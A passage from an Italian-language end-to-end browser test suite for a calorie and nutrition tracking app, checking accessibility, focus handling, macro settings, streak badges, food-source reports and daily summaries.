    await a.page.waitForFunction(() => document.querySelector('#food-suggest').offsetParent && document.querySelector('#food-results [data-food-id]') && /activ/i.test(document.querySelector('#food-results').textContent));
    const said = await a.page.evaluate(() => { window.changes.disconnect(); return window.said.map(one => one.text); });
    ok('un refuso si corregge senza dire prima «Nessun risultato»', said.length > 0 && !said.some(text => /^Nessun risultato|Crea$/.test(text) && !/^Prodotti/.test(text)), said.join(' | '));
  },

  // Con il dito il contorno del fuoco non si vede e aprire una finestra non apre la tastiera; con la tastiera il contorno c'è. (Safari lo disegna anche quando è il codice a spostare il fuoco.)
  async fuoco({ start, ok }) {
    const a = await start({ seed: { logs: { [dayKey(0)]: day({ breakfast: [entry(200)] }) } }, context: { hasTouch: true } });
    const focused = () => a.page.evaluate(() => { const el = document.activeElement, style = getComputedStyle(el), dialog = document.querySelector('dialog[open]');
      return { name: `${dialog?.id ?? 'pagina'}: ${el.id || el.getAttribute('aria-label') || el.textContent.trim().slice(0, 20) || el.tagName}`, ring: style.outlineStyle !== 'none' && parseFloat(style.outlineWidth) > 0,
        keyboard: el.matches('input:not([type=radio], [type=checkbox]), textarea'), inside: Boolean(dialog?.contains(el)) }; });
    const rings = [], keyboards = [], outside = [];
    const note = ({ name, ring, keyboard, inside }, dialog = true) => { if (ring) rings.push(name); if (keyboard) keyboards.push(name); if (dialog && !inside) outside.push(name); };
    for (const opener of ['#add-food-button', '#streak-badge', '#journal-open', '#plan-tomorrow', '[data-open-dialog="water-dialog"]', '[data-open-dialog="supplements-dialog"]', '[data-meal-id=breakfast]']) {
      await a.$(opener).first().tap(); await a.page.waitForTimeout(300); note(await focused(), opener !== '#plan-tomorrow');
      if (opener === '#plan-tomorrow') await a.$('#day-banner-back').tap(); else { await a.page.goBack(); await a.settled(); note(await focused(), false); }
    }
    await a.$('#add-food-button').tap(); await a.$('#food-search').fill('mela'); await a.$('#food-results [data-food-id]').first().tap(); await a.page.waitForSelector('#food-picker', { state: 'visible' }); note(await focused());
    ok('con il dito: nessun contorno aprendo e chiudendo le finestre, o scegliendo un alimento', rings.length === 0, rings.join(' | '));
    ok('aprire una finestra non apre la tastiera', keyboards.length === 0, keyboards.join(' | '));
    ok('il fuoco entra nella finestra aperta', outside.length === 0, outside.join(' | '));
    while (await a.isOpen('#food-dialog')) { await a.page.goBack(); await a.settled(); }
    await a.$('#streak-badge').tap(); await a.page.waitForTimeout(100);
    await a.page.keyboard.press('Tab');
    const typed = await focused();
    ok('con la tastiera il contorno c\'è, e il primo Tab porta al primo pulsante della finestra', typed.ring && typed.name === 'streak-dialog: streak-close', typed.name);
  },

  // Da tastiera o con un lettore di schermo: premuto un comando il fuoco resta lì anche se la sua lista si ridisegna, e se il comando sparisce passa a quello accanto. Mai all'inizio della pagina.
  async tastiera({ start, ok }) {
    const food = id => ({ id, name: `Zuppa ${id}`, custom: true, per100g: { kcal: 60, protein: 3, carbs: 8, fat: 2 } });
    const items = ['Riso', 'Uova'].map(name => ({ foodId: null, name, grams: 100, kcal: 130, protein: 8, carbs: 20, fat: 2 }));
    const a = await start({ seed: {
      profile: { ...PROFILE, macroGoals: { mode: 'percent', protein: 30, carbs: 40, fat: 30 } },
      logs: Object.fromEntries(Array.from({ length: 20 }, (_, i) => [dayKey(i), day({ breakfast: [entry(200), entry(90, { foodId: 'uovo', name: 'Uovo' })] })])), customFoods: [food('mio-1'), food('mio-2')],
      favorites: [{ id: 'f1', name: 'Cena tipo', items }, { id: 'f2', name: 'Pranzo tipo', items }], exercises: { [dayKey(0)]: [{ id: 'x1', name: 'Corsa', kcal: 200 }, { id: 'x2', name: 'Nuoto', kcal: 100 }] },
      habits: { water: {}, weight: [0, 3, 6].map(back => ({ date: dayKey(back), kg: 65 })), supplements: [{ id: 's1', name: 'Magnesio' }, { id: 's2', name: 'Vitamina D' }], checks: {} } } });
    const wrong = [];
    /** Preme `command` e guarda dove finisce il fuoco: lì, o su `then`. Due fotogrammi: a ciò che si nasconde il browser toglie il fuoco un attimo dopo. */
    const press = async (command, then = command, key = 'Enter') => {
      await a.$(command).first().focus(); await a.page.keyboard.press(key);
      await a.page.evaluate(() => new Promise(done => requestAnimationFrame(() => requestAnimationFrame(done)))); await a.until(s => document.activeElement.matches(s), then);
      const at = await a.page.evaluate(s => { const el = document.activeElement; return el.matches(s) ? null : el.getAttribute('aria-label') || el.id || el.outerHTML.slice(0, 90); }, then);
      if (at !== null) wrong.push(`${command} → ${at}`);
    };
    await a.go('#recipes'); await press('[data-library-filter="food"]'); await press('[data-library-filter="all"]');
    await a.go('#progress'); await press('#stats-period [data-period="month"]'); await press('#weight-range [data-range]:not([aria-pressed="true"])', '#weight-range [aria-pressed="true"]');
    // Arrivati in fondo il pulsante si spegne ma il fuoco ci resta: passando a quello accanto, chi lo tiene premuto tornerebbe indietro.
    await press('#stats-prev'); await press('#stats-next'); await press('#stats-next');
    // Tenendo premuto Invio si toglie una riga sola, anche se il fuoco è già su quella dopo.
    await a.$(`[data-weight-date="${dayKey(3)}"]`).focus(); for (let i = 0; i < 3; i++) { await a.page.keyboard.down('Enter'); await a.page.waitForTimeout(60); } await a.page.keyboard.up('Enter');
    if ((await a.stored('habits')).weight.length !== 2) wrong.push(`Invio tenuto premuto: restano ${(await a.stored('habits')).weight.length} pesate su 3`);
    await press(`[data-weight-date="${dayKey(6)}"]`, `[data-weight-date="${dayKey(0)}"]`);
    await a.go('#settings/macros'); await press('#macro-reset');
    await a.go('#diary'); await press('#diary-more', `[data-open-day="${dayKey(14)}"]`);
    await a.go('#home'); await press('#notice [data-notice="snooze"]', '[data-view="home"] :is(button, a)'); await press(`[data-week-day="${dayKey(1)}"]`); await press('#day-banner-back', '[data-view="home"] :is(button, a)');
    await press('#plan-tomorrow', '#day-banner-back'); await a.$('#day-banner-back').click();
    ok('filtri, periodi, righe tolte, avvisi chiusi: il fuoco resta lì o passa a quello accanto', wrong.length === 0, wrong.splice(0).join(' | '));
    await a.$('[data-exercise="x1"]').focus(); await a.page.keyboard.press('Enter'); await a.page.fill('#exercise-form [name=kcal]', '300'); await press('#exercise-form [type=submit]', '[data-exercise="x1"]');
    await a.$('[data-open-dialog="supplements-dialog"]').focus(); await a.page.keyboard.press('Enter'); await press('[data-supplement-id="s1"]', '[data-supplement-id="s1"]', 'Space'); await press('[data-remove-id="s1"]', '[data-remove-id="s2"]');
    await a.page.keyboard.press('Escape'); await a.settled();
    await a.go('#recipes'); await a.$('[data-library-edit="custom"][data-id="mio-2"]').focus(); await a.page.keyboard.press('Enter'); await press('#food-close', '[data-library-edit="custom"][data-id="mio-2"]'); await a.settled(); await a.go('#home');
    await a.$('[data-meal-id=dinner]').focus(); await a.page.keyboard.press('Enter'); await press('[data-recent-add-id="uovo"]'); await press('[data-favorite-id="f1"]');
    await a.page.fill('#food-search', 'zuppa'); await a.page.waitForSelector('[data-delete-food-id="mio-1"]'); await press('[data-delete-food-id="mio-1"]', '#food-results button');
    await a.page.fill('#food-search', 'yogurt'); await a.page.waitForSelector('#food-more', { state: 'visible' });
    const shown = await a.$('#food-results [data-food-id]').count();
    await a.$('#food-more').focus(); await a.page.keyboard.press('Enter'); await a.until(n => document.querySelectorAll('#food-results [data-food-id]').length > n, shown);
    await a.until(n => document.activeElement === document.querySelectorAll('#food-results [data-food-id]')[n], shown);
    if (!(await a.page.evaluate(n => document.activeElement === document.querySelectorAll('#food-results [data-food-id]')[n], shown))) wrong.push(`#food-more → ${await a.page.evaluate(() => document.activeElement.id || document.activeElement.tagName)}`);
    // Scelto e aggiunto: un recente resta nell'elenco, e si torna lì; una riga trovata cercando non c'è più (la ricerca si svuota), e si resta nella finestra come appena aperta.
    await a.$('#food-results [data-food-id]').first().focus(); await a.page.keyboard.press('Enter'); await press('#food-add', '#food-dialog');
    await a.$('[data-recent-id="uovo"]').focus(); await a.page.keyboard.press('Enter');
    for (let i = 0; i < 5; i++) await press('#food-count-minus'); if (!/^½ ×/.test(await a.text('#food-count-text'))) wrong.push(`«−» premuto fino in fondo: ${await a.text('#food-count-text')}`);
    await press('#food-add', '[data-recent-id="uovo"]');
    await a.page.keyboard.press('Escape'); await a.settled(); await a.$('[data-meal-id=breakfast]').focus(); await a.page.keyboard.press('Enter'); await a.$('#food-meal-bar').click();
    await a.$('#food-entries [data-edit-entry-id]').first().focus(); await a.page.keyboard.press('Enter'); await a.page.fill('#food-grams', '120'); await press('#food-add', '#food-entries [data-edit-entry-id]');
    ok('anche nelle finestre, e chiudendole si torna alla riga da cui si era partiti', wrong.length === 0, wrong.join(' | '));
  },

  async onboarding({ start, ok }) {
    const a = await start({ profile: null });
    await a.page.fill('#onboarding-form [name=name]', 'Ada'); await a.page.fill('#onboarding-form [name=age]', '30');
    await a.page.fill('#onboarding-form [name=weightKg]', '65'); await a.page.fill('#onboarding-form [name=heightCm]', '168');
    await a.$('#onboarding-sex label').nth(1).click();
    await a.$('#onboarding-form button[type=submit]').click();
    await a.$('#welcome-dialog summary').click();
    await a.$('#welcome-manual-kcal input').fill('1650'); await a.$('#welcome-manual-kcal button[type=submit]').click();
    ok('riepilogo: l\'obiettivo a mano aggiorna subito i target', /^1\.650 kcal/.test(await a.text('#welcome-targets')) && (await a.stored('profile')).manualKcal === 1650, await a.text('#welcome-targets'));
    ok('nessun overflow nella finestra', await a.$('#welcome-dialog').evaluate(d => d.scrollWidth <= d.clientWidth));
    await a.$('#welcome-macros').click(); await a.until(() => document.querySelector('#macro-card').offsetParent);
    ok('«Personalizza i macro» apre la scheda e chiude la finestra', !(await a.isOpen('#welcome-dialog')) && await a.$('#macro-card').isVisible());
    await a.page.goBack(); await a.until(() => document.querySelector('[data-view=home]').offsetParent);
    ok('«indietro» torna alla Home in un passo', (await a.page.evaluate(() => location.hash)) === '' && await a.$('[data-view=home]').isVisible());
  },

  async macro({ start, ok }) {
    const a = await start({ hash: '#settings/macros', seed: { profile: { ...PROFILE, manualKcal: 2000 } } });
    const fields = async () => [await a.$('#macro-protein').inputValue(), await a.$('#macro-carbs').inputValue(), await a.$('#macro-fat').inputValue()].join('/');
    await a.$('[data-preset=balanced]').click();
    ok('preset Bilanciato', (await fields()) === '25/45/30' && (await a.$('[data-preset=balanced]').getAttribute('aria-pressed')) === 'true');
    await a.$('#macro-protein').fill('30');
    ok('totale sbagliato: lo dice e offre «Porta a 100%»', /105% · 5 in più/.test(await a.text('#macro-total')) && await a.$('#macro-balance').isVisible());
    await a.$('#macro-form button[type=submit]').click();
    ok('con un totale sbagliato non salva', /per salvare serve 100%/.test(await a.text('#macro-error')) && !(await a.stored('profile')).macroGoals);
    await a.$('#macro-balance').click();
    ok('bilanciato sui carboidrati', (await fields()) === '30/40/30');
    await a.$('#macro-form button[type=submit]').click();
    ok('salvato in percentuale', (await a.stored('profile')).macroGoals?.carbs === 40);
    await a.$('#macro-mode label').nth(1).click();
    ok('passando a Grammi i valori si convertono', (await fields()) === '150/199/67', await fields());
    await a.$('#macro-fat').fill('20');
    ok('grammi: scostamento e avvisi che non bloccano', /kcal rispetto all'obiettivo/.test(await a.text('#macro-total')) && (await a.$('#macro-warnings li').count()) === 2, await a.text('#macro-total'));
    await a.$('#macro-form button[type=submit]').click();
    ok('salvato in grammi', (await a.stored('profile')).macroGoals?.mode === 'grams');
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.go('#home');
    ok('la Home usa i grammi scelti', /\/ 20 g/.test(await a.text('#macros')));
    await a.go('#settings/macros'); await a.$('#macro-reset').click();
    ok('«Ripristina default Fitkia»', !(await a.stored('profile')).macroGoals && /Default Fitkia/.test(await a.text('#macro-current')));
  },

  async anello({ start, ok }) {
    const kcals = [1700, 2050, 2200, 900];                  // da lunedì 7 a giovedì 10 (oggi), obiettivo 2.000
    const a = await start({ seed: { profile: { ...PROFILE, manualKcal: 2000 }, logs: Object.fromEntries(kcals.map((kcal, i) => [dayKey(3 - i), day({ lunch: [entry(kcal)] })])) } });
    const ring = () => a.$('#kcal-ring').getAttribute('aria-label');
    ok('sotto l\'85%: colore del tema, nessuna etichetta', /stroke-brand/.test(await a.$('#ring-progress').getAttribute('class')) && !(await a.$('#kcal-status').isVisible()));
    ok('sette pallini, i futuri tratteggiati', (await a.$('#week-dots li').count()) === 7 && (await a.$('#week-dots .border-dashed').count()) === 3);
    ok('stati a parole: in, in, sopra, sotto', /7 dic: in target.*8 dic: in target.*9 dic: sopra il target.*oggi: sotto il target/.test(await a.text('#week-dots')), await a.text('#week-dots'));
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.go('#diary'); await a.$(`[data-open-day="${dayKey(2)}"]`).click(); await a.until(() => document.querySelector('[data-view=home]').offsetParent);
    ok('2.050 su 2.000 è verde: «In target», non un eccesso', /stroke-ok-fill/.test(await a.$('#ring-progress').getAttribute('class')) && (await a.text('#kcal-status')) === 'In target' && /50 kcal in più/.test(await ring()), await ring());
    await a.go('#diary'); await a.$(`[data-open-day="${dayKey(1)}"]`).click(); await a.until(() => document.querySelector('[data-view=home]').offsetParent);
    ok('2.200 su 2.000 è terracotta, e lo dice a parole', /stroke-over-fill/.test(await a.$('#ring-progress').getAttribute('class')) && (await a.text('#kcal-status')) === 'Sopra il target');
  },

  async pasti({ start, ok }) {
    const a = await start({ seed: { logs: { [dayKey(0)]: day({ lunch: [entry(300, { fiberG: 4 }), entry(200, { fiberG: 0, saltG: 0.5 }), entry(100)], snack: [] }) } } });
    const toggle = a.$('[data-meal-nutrients=lunch]'), panel = a.$('#meal-nutrients-lunch');
    ok('chiuso all\'inizio, e il pasto vuoto non ha niente da aprire', (await toggle.getAttribute('aria-expanded')) === 'false' && !(await panel.isVisible()) && (await a.$('[data-meal-nutrients]').count()) === 1);
    ok('bersaglio di almeno 44 px', (await toggle.boundingBox()).height >= 44);
    await toggle.focus(); await a.page.keyboard.press('Enter'); await a.page.waitForTimeout(350);
    ok('si apre da tastiera e il fuoco resta', (await toggle.getAttribute('aria-expanded')) === 'true' && await panel.isVisible() && await toggle.evaluate(el => el === document.activeElement));
    ok('fibre 4 g su 2 alimenti di 3, zuccheri assenti', /Fibre\s*4 g\s*2\/3 alimenti/.test(await a.text('#meal-nutrients-lunch')) && !/Zuccheri/.test(await a.text('#meal-nutrients-lunch')), await a.text('#meal-nutrients-lunch'));
    await a.$('[data-meal-id=lunch]').click(); await a.$('#food-dialog').getByText('Solo calorie', { exact: false }).first().click();
    await a.page.fill('#quick-form [name=kcal]', '500'); await a.$('#quick-save').click(); await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(150);
    const text = await a.text('#meal-nutrients-lunch');
    ok('dopo «Solo calorie» resta aperto e dice che i macro non sono specificati', await panel.isVisible() && /Proteine\s*30 g\s*3\/4 alimenti/.test(text) && /«Solo calorie» non dice/.test(text), text);
    ok('nessun overflow a 360 px', await a.noOverflow());
    // Un pasto salvato si aggiorna con quello che c'è adesso nel pasto aperto: il pulsante lo nomina con il suo articolo, e si annulla.
    const b = await start({ at: '2026-12-10T19:30:00', seed: { logs: { [dayKey(0)]: day({ dinner: [entry(300), entry(200)] }) }, favorites: [{ id: 'f1', name: 'Cena tipo', items: [{ foodId: null, name: 'Riso', grams: 100, kcal: 130, protein: 3, carbs: 28, fat: 0 }] }] }, hash: '#recipes' });
    await b.$('[data-library-edit="edit-favorite"]').first().click(); await b.page.waitForTimeout(100);
    const label = await b.text('#favorite-edit-replace'), rows = () => b.$('#favorite-edit-items > li').count();
    await b.$('#favorite-edit-replace').click(); await b.page.waitForTimeout(60);
    const replaced = await rows(), toast = await b.text('#food-undo');
    await b.$('#food-undo button').click(); await b.page.waitForTimeout(60);
    ok('pasto salvato: «Usa la cena di adesso», e si annulla', label === 'Usa la cena di adesso' && replaced === 2 && /Alimenti sostituiti con la cena di adesso/.test(toast) && (await rows()) === 1, JSON.stringify([label, replaced, toast, await rows()]));
  },

  async fonte({ start, ok }) {
    const a = await start({});
    const pick = async (query, id) => { await a.$('#food-search').fill(query); await a.page.clock.runFor(600); await a.$(`[data-food-id="${id}"]`).first().click(); };
    await a.$('[data-meal-id=lunch]').click();
    await pick('uovo', 'uovo');
    ok('voce curata', /Curato Fitkia/.test(await a.text('#food-source')) && !(await a.$('#food-source-note').isVisible()));
    await a.$('#food-source').click();
    ok('la spiegazione si apre al tocco', await a.$('#food-source-note').isVisible() && (await a.$('#food-source').getAttribute('aria-expanded')) === 'true');
    await a.$('#food-report').click();
    ok('«Segnala errore su questo alimento» prepara il testo con id, fonte e valori', await a.isOpen('#report-dialog') && /ID: uovo\nFonte: Curato Fitkia/.test(await a.$('#report-text').inputValue()) && /- Proteine: 12,6 g/.test(await a.$('#report-text').inputValue()));
    ok('una voce curata non manda a Open Food Facts', !(await a.$('#report-off').isVisible()));
    const report = await a.$('#report-text').inputValue();
    await a.$('#report-copy').click(); await a.until(() => document.querySelector('#report-status').textContent.trim());
    const said = await a.text('#report-status');
    await a.$('#report-text').fill(''); await a.$('#report-text').press('Control+V');
    ok('il testo finisce negli appunti', (await a.$('#report-text').inputValue()) === report && /Testo copiato/.test(said), said);
    await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(100);
    ok('Esc chiude la segnalazione e lascia aperto l\'alimento', !(await a.isOpen('#report-dialog')) && await a.isOpen('#food-dialog') && await a.$('#food-picker').isVisible());
    await a.$('#custom-edit').click(); await a.$('#custom-food-save').click(); await a.page.waitForTimeout(100);
    const [copy] = await a.stored('foods');
    ok('la copia ricorda da dove viene', copy?.copiedFrom === 'curated', JSON.stringify(copy));
    ok('e dice «Modificato da te»', /Modificato da te/.test(await a.text('#food-source')), await a.text('#food-source'));
    await a.$('#food-source').click();
    ok('un alimento tuo non si segnala', await a.$('#food-source-note').isVisible() && !(await a.$('#food-report').isVisible()));
    ok('nessun overflow nel foglio', await a.$('#food-dialog').evaluate(d => d.scrollWidth <= d.clientWidth));
  },

  async nutriscore({ start, ok }) {
    // Il dizionario in repo non ha ancora i voti: qui se ne serve uno piccolo in formato v3, con un voto vero e un prodotto che non l'ha.
    const TSV = ['#fitkia-foods v3', '8000500310427\tBarretta prova\tKinder\t572\t8.6\t49.5\t37\t22\t\t2\t17.3\t0.27\t41.2\te',
      '8076800195057\tSpaghetti prova\tBarilla\t359\t13\t71\t2\t85\t\t3\t0.5\t0.01\t3.2\t'].join('\n') + '\n';
    const logs = { [dayKey(1)]: day({ lunch: [entry(126, { foodId: 'off-8000500310427', name: 'Kinder Bueno', grams: 22 })] }) };
    const a = await start({ seed: { logs } });
    await a.ctx.route('**/foods-it.tsv', route => route.fulfill({ status: 200, contentType: 'text/tab-separated-values', body: TSV }));
    await a.page.reload(); await a.page.waitForSelector('#app-section', { state: 'visible' });
    const score = () => a.$('#food-nutri-score');
    const pick = async (query, id) => { await a.$('#food-search').fill(query); await a.page.clock.runFor(600); await a.page.waitForTimeout(150); await a.$(`[data-food-id="${id}"]`).first().click(); await a.page.waitForTimeout(80); };
    await a.$('[data-meal-id=lunch]').click();
    await a.page.clock.runFor(600);
    await a.$('[data-recent-id="off-8000500310427"]').first().click(); await a.page.waitForTimeout(300);
    ok('dai Recenti il voto si chiede al dizionario', await score().isVisible());
    await pick('barretta prova', 'off-8000500310427');
    ok('prodotto di marca con il voto: testo e attribuzione', /^Nutri-Score: E\s*voto di Open Food Facts$/.test(await a.text('#food-nutri-score')), await a.text('#food-nutri-score'));
    ok('nessuna immagine: solo testo', (await a.$('#food-nutri-score img, #food-nutri-score svg').count()) === 0);
    if (process.env.SHOT) await a.page.screenshot({ path: process.env.SHOT });
    ok('nessun overflow nel foglio', await a.$('#food-dialog').evaluate(d => d.scrollWidth <= d.clientWidth));
    await pick('spaghetti prova', 'off-8076800195057');
    ok('prodotto senza voto: non si mostra niente', !(await score().isVisible()));
    await pick('uovo', 'uovo');
    ok('voce curata: non si mostra niente', !(await score().isVisible()));
  },

  async serie({ start, ok }) {
    const logs = backs => Object.fromEntries(backs.map(back => [dayKey(back), day({ lunch: [entry(500)] })]));
    const badge = a => a.$('#streak-badge').getAttribute('aria-label');
    const color = (a, selector = '#streak-badge .streak-outer') => a.$(selector).last().evaluate(el => getComputedStyle(el).stroke);
    // Serie di 6 giorni fino a ieri: oggi il settimo.
    const a = await start({ seed: { logs: logs([6, 5, 4, 3, 2, 1]) } });
    ok('in attesa: 6 giorni, fiamma albicocca, oggi da registrare', /6 giorni, fiamma Albicocca, oggi non ancora/.test(await badge(a)) && (await a.$('#streak-badge .streak-pending').count()) === 1 && (await color(a)) === 'rgb(219, 105, 58)', await color(a));
    ok('badge di almeno 44 px', (await a.$('#streak-badge').boundingBox()).height >= 44);
    await a.$('#streak-badge').click();
    const sheet = await a.text('#streak-content');
    ok('il foglio dice fascia, serie, record, prossimo colore e Recupero', /Ritmo\s*Fiamma Albicocca/.test(sheet) && /Serie attuale\s*6 giorni/.test(sheet) && /Record\s*6 giorni/.test(sheet) && /1 giorno alla fiamma Corallo/.test(sheet) && /Recupero\s*6\/7/.test(sheet), sheet.slice(0, 300));
    const stages = await a.$('#streak-content [data-stage]').evaluateAll(list => list.map(li => `${li.dataset.stage}:${li.querySelector('.streak-active') ? 'piena' : 'contorno'}${li.getAttribute('aria-current') ? '*' : ''}`).join(' '));
    ok('le tappe: due raggiunte, cinque da raggiungere', stages === 'spark:piena warm:piena* steady:contorno golden:contorno azure:contorno indigo:contorno master:contorno', stages);
    // «Una riga» dipende dal carattere: si misura con Arial (o il suo gemello Liberation Sans, su Linux), che c'è ovunque ed è largo come quello dei telefoni.
    ok('nessun overflow nel foglio, e la regola sta in una riga', await a.$('#streak-dialog').evaluate(d => {
      const rule = d.querySelector('#streak-content > p:last-child'), fits = d.scrollWidth <= d.clientWidth;
      rule.style.fontFamily = 'Arial, "Liberation Sans", sans-serif'; const { height } = rule.getBoundingClientRect(); rule.style.fontFamily = '';
      return fits && height < 20;
    }));
    await a.page.keyboard.press('Escape'); ok('Esc chiude', !(await a.isOpen('#streak-dialog')));
    await a.settled(); await a.$('#streak-badge').click(); await a.page.goBack(); await a.settled();
    ok('«indietro» chiude e resta in Home', !(await a.isOpen('#streak-dialog')) && await a.$('[data-view=home]').isVisible());
    await a.$('#streak-badge').click(); await a.page.mouse.click(180, 5); ok('tocco fuori chiude', !(await a.isOpen('#streak-dialog')));
    await a.settled(); await a.$('#streak-badge').click(); await a.$('[data-streak-add]').click();
    ok('«Aggiungi pasto» apre il foglio alimenti', await a.isOpen('#food-dialog') && !(await a.isOpen('#streak-dialog')));
    await a.$('#food-dialog').getByText('Solo calorie', { exact: false }).first().click();
    await a.page.fill('#quick-form [name=kcal]', '400'); await a.$('#quick-save').click();
    ok('finché il foglio copre la Home la fiamma aspetta', (await a.stored('streak'))?.ignitedOn == null);
    // Il browser annuncia la chiusura un attimo dopo, e con il computer carico l'attimo si allunga: l'orologio della pagina sta fermo, così l'accensione non finisce prima di averla guardata.
    await a.page.clock.pauseAt(await a.page.evaluate(() => Date.now()) + 1000); await a.page.keyboard.press('Escape'); await soon(async () => (await a.$('#streak-badge .streak-ignite').count()) === 1);
    ok('chiuso il foglio si accende, cambia colore e lo dice', (await a.$('#streak-badge .streak-ignite').count()) === 1 && (await a.$('#streak-badge .streak-rise').count()) === 1 && (await a.stored('streak')).ignitedOn === dayKey(0) && /7 giorni di fila: la fiamma ora è Corallo\./.test(await a.text('#app-toast')), await a.text('#app-toast'));
    await a.page.clock.runFor(1500);
    ok('finito il passaggio resta la fiamma corallo', (await a.$('#streak-badge .streak-ignite').count()) === 0 && (await a.$('#streak-badge .streak-was').count()) === 0 && (await color(a)) === 'rgb(201, 84, 90)', await color(a));
    await a.page.clock.resume();
    // Una volta per data: togliendo e rimettendo il pasto la fiamma torna in attesa e si riaccende, ma senza ripetere l'animazione.
    const today = await a.stored('logs');
    await a.page.evaluate(key => { const box = JSON.parse(localStorage.getItem('fitkia:v1:logs')); delete box.data[key]; localStorage.setItem('fitkia:v1:logs', JSON.stringify(box)); }, dayKey(0));
    await a.page.reload(); await a.page.waitForSelector('#streak-badge .streak-pending');
    await a.page.evaluate(logs => { const box = JSON.parse(localStorage.getItem('fitkia:v1:logs')); box.data = logs; localStorage.setItem('fitkia:v1:logs', JSON.stringify(box)); }, today);
    await a.page.reload(); await a.page.waitForSelector('#streak-badge .streak-active');
    ok('nello stesso giorno non si ripete, neanche riaprendo', (await a.$('#streak-badge .streak-ignite').count()) === 0 && /7 giorni, fiamma Corallo, oggi registrato/.test(await badge(a)));
    await a.go('#settings/appearance'); await a.$('#streak-visible').click(); await a.go('#home');
    ok('si nasconde dalle Impostazioni', !(await a.$('#streak-badge').isVisible()) && (await a.stored('streak')).hidden === true);
    // Ieri saltato con un Recupero in riserva, oggi registrato: conferma una volta sola.
    const b = await start({ at: '2026-12-10T19:30:00', seed: { logs: logs([8, 7, 6, 5, 4, 3, 2, 0]) } });   // ora di cena: c'è anche un prossimo passo
    ok('Recupero: conferma chiara e fiamma ghiaccio', /ho usato un Recupero.*8 giorni/.test(await b.text('#streak-notice')) && (await b.$('#streak-badge .streak-frozen').count()) === 1, await b.text('#streak-notice'));
    ok('un avviso alla volta: il promemoria del backup e il prossimo passo aspettano', !(await b.$('#notice').isVisible()) && !(await b.$('#next-step').isVisible()));
    await b.$('#streak-notice-ok').click();
    ok('chiuso il primo, tocca al backup', /solo su questo dispositivo/.test(await b.text('#notice')) && (await b.$('#notice').isVisible()) && !(await b.$('#next-step').isVisible()));
    await b.$('#notice [data-notice=snooze]').click();
    ok('«Più tardi» lascia il posto al prossimo passo', !(await b.$('#notice').isVisible()) && (await b.$('#next-step').isVisible()));
    await b.page.reload(); await b.page.waitForSelector('#streak-badge');
    ok('una volta confermato non torna', !(await b.$('#streak-notice').isVisible()) && (await b.stored('streak')).freezes.join() === dayKey(1));
    await b.$('#streak-badge').click();
    ok('il foglio dice «Recupero usato», accanto alla fascia', /Prima settimana\s*Fiamma Corallo\s*Recupero usato/.test(await b.text('#streak-content')) && (await color(b)) === 'rgb(42, 108, 136)', (await b.text('#streak-content')).slice(0, 120));
    // «Riduci animazioni»
    const c = await start({ seed: { logs: logs([2, 1]) }, context: { reducedMotion: 'reduce', viewport: { width: 1000, height: 800 } } });
    ok('riduci animazioni: il respiro non gira', await c.$('#streak-badge .streak-body').evaluate(el => { const style = getComputedStyle(el); return style.animationIterationCount === '1' && parseFloat(style.animationDuration) < 0.001; }));
    await c.$('#streak-badge').click(); await c.page.waitForTimeout(350);
    ok('su uno schermo largo è una finestra al centro', await c.$('#streak-dialog').evaluate(d => { const r = d.getBoundingClientRect(); return r.bottom < innerHeight && r.top > 0; }));
    // I colori seguono il tema, quello del telefono e quello scelto a mano; ciò che è pianificato per domani non accende niente.
    const long = Array.from({ length: 44 }, (_, i) => i);
    const dark = await start({ seed: { logs: logs(long), plans: { [dayKey(-1)]: day({ lunch: [entry(500)] }) } }, context: { colorScheme: 'dark' } });
    ok('al buio: zaffiro più chiaro, e il piano di domani non conta', (await color(dark)) === 'rgb(120, 171, 234)' && /44 giorni, fiamma Zaffiro/.test(await badge(dark)), `${await color(dark)} ${await badge(dark)}`);
    const light = await start({ seed: { logs: logs(long), meta: { appearance: { theme: 'light' } } }, context: { colorScheme: 'dark' } });
    ok('tema chiaro scelto su un telefono al buio: zaffiro del tema chiaro', (await color(light)) === 'rgb(63, 125, 204)', await color(light));
    const forced = await start({ seed: { logs: logs(long), meta: { appearance: { theme: 'dark' } } } });
    ok('tema scuro scelto su un telefono in chiaro: zaffiro del tema scuro', (await color(forced)) === 'rgb(120, 171, 234)', await color(forced));
  },

  async riepilogo({ start, ok }) {
    const logs = { [dayKey(0)]: day({ lunch: [entry(900, { saltG: 1 }), entry(300)] }), [dayKey(1)]: day({ lunch: [entry(1900)] }) };
    const a = await start({ seed: { logs } });
    ok('a pranzo non c\'è ancora', !(await a.$('#day-summary').isVisible()));
    await a.go('#diary'); await a.$(`[data-open-day="${dayKey(1)}"]`).click(); await a.until(() => document.querySelector('[data-view=home]').offsetParent);
    ok('su un giorno passato c\'è sempre', /Bene\s*Calorie in target/.test(await a.text('#day-summary-body')), await a.text('#day-summary-body'));
    const b = await start({ seed: { logs }, at: '2026-12-10T18:00:00' });
    ok('dalle 18 compare su oggi, con i dati parziali dichiarati', /Da migliorare\s*Ti restano/.test(await b.text('#day-summary-body')) && /noti/i.test(await b.text('#day-summary-body')), await b.text('#day-summary-body'));
    await b.$('#journal-open').click();
    ok('«Com\'è andata oggi?» apre umore, note e lo stesso riepilogo', (await b.$('#journal-mood button').count()) === 5 && await b.$('#journal-note').isVisible() && await b.$('#journal-summary').isVisible() && (await b.text('#journal-summary-body')) === (await b.text('#day-summary-body')));
    await a.go('#home'); await a.$('#day-banner-back').click(); await a.$('#journal-open').click();
    ok('a pranzo il foglio ha solo umore e note', await a.$('#journal-note').isVisible() && !(await a.$('#journal-summary').isVisible()));
    const c = await start({ at: '2026-12-10T21:00:00' });
    ok('senza pasti non dice niente', !(await c.$('#day-summary').isVisible()));
  },

  async misure({ start, ok }) {
    const a = await start({ hash: '#progress', seed: { measures: [{ date: dayKey(20), waist: 84 }, { date: dayKey(6), waist: 82.5, hips: 100 }] } });
    await a.$('[data-metric=waist]').click();
    ok('grafico e differenze della vita', (await a.$('#weight-chart [data-point-date]').count()) === 2 && /−1,5 cm dalla prima/.test(await a.text('#weight-goal-summary')), await a.text('#weight-goal-summary'));
    await a.$('#measures-form button[type=submit]').click();
    ok('niente di scritto: lo dice', /almeno una misura/.test(await a.text('#measures-form')));
    await a.page.fill('#measures-form [name=waist]', '81,8'); await a.$('#measures-form button[type=submit]').click();
